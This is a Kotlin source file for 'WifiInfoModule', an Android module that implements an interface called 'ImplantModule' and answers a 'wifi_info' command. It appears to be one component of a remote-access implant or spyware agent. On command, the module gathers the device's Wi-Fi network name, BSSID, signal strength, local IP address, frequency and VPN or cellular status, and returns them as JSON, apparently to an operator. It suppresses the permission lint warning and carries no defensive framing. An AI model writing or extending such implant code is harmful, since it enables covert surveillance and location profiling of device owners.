package com.platform.agent.modules

import android.annotation.SuppressLint
import android.content.Context
import android.net.ConnectivityManager
import android.net.NetworkCapabilities
import android.net.wifi.WifiManager
import android.os.Build
import org.json.JSONObject

object WifiInfoModule : ImplantModule {
    override val commandName = "wifi_info"

    @SuppressLint("MissingPermission")
    override fun execute(context: Context, params: JSONObject): JSONObject {
        return try {
            val cm = context.getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
            val wm = context.applicationContext.getSystemService(Context.WIFI_SERVICE) as WifiManager
            val wifiEnabled = try { wm.isWifiEnabled } catch (_: Exception) { false }
            val network = cm.activeNetwork
            val caps = network?.let { cm.getNetworkCapabilities(it) }
            val hasWifi = caps?.hasTransport(NetworkCapabilities.TRANSPORT_WIFI) == true
            val hasCell = caps?.hasTransport(NetworkCapabilities.TRANSPORT_CELLULAR) == true
            val hasVpn = caps?.hasTransport(NetworkCapabilities.TRANSPORT_VPN) == true
            val info = try { wm.connectionInfo } catch (_: Exception) { null }
            val ssid = info?.ssid?.trim('"') ?: ""
            val bssid = info?.bssid ?: ""
            val rssi = info?.rssi ?: 0
            val linkSpeed = info?.linkSpeed ?: 0
            val ip = info?.ipAddress ?: 0
            val ipStr = if (ip != 0) {
                String.format(
                    "%d.%d.%d.%d",
                    ip and 0xff,
                    ip shr 8 and 0xff,
                    ip shr 16 and 0xff,
                    ip shr 24 and 0xff
                )
            } else ""
            JSONObject()
                .put("ok", true)
                .put("wifi_enabled", wifiEnabled)
                .put("connected_wifi", hasWifi)
                .put("connected_cellular", hasCell)
                .put("vpn", hasVpn)
                .put("ssid", ssid)
                .put("bssid", bssid)
                .put("rssi", rssi)
                .put("link_speed_mbps", linkSpeed)
                .put("ip", ipStr)
                .put("frequency", if (Build.VERSION.SDK_INT >= 21) info?.frequency ?: 0 else 0)
        } catch (ex: Exception) {
            JSONObject().put("ok", false).put("error", ex.message ?: "wifi_info_failed")
        }
    }
}
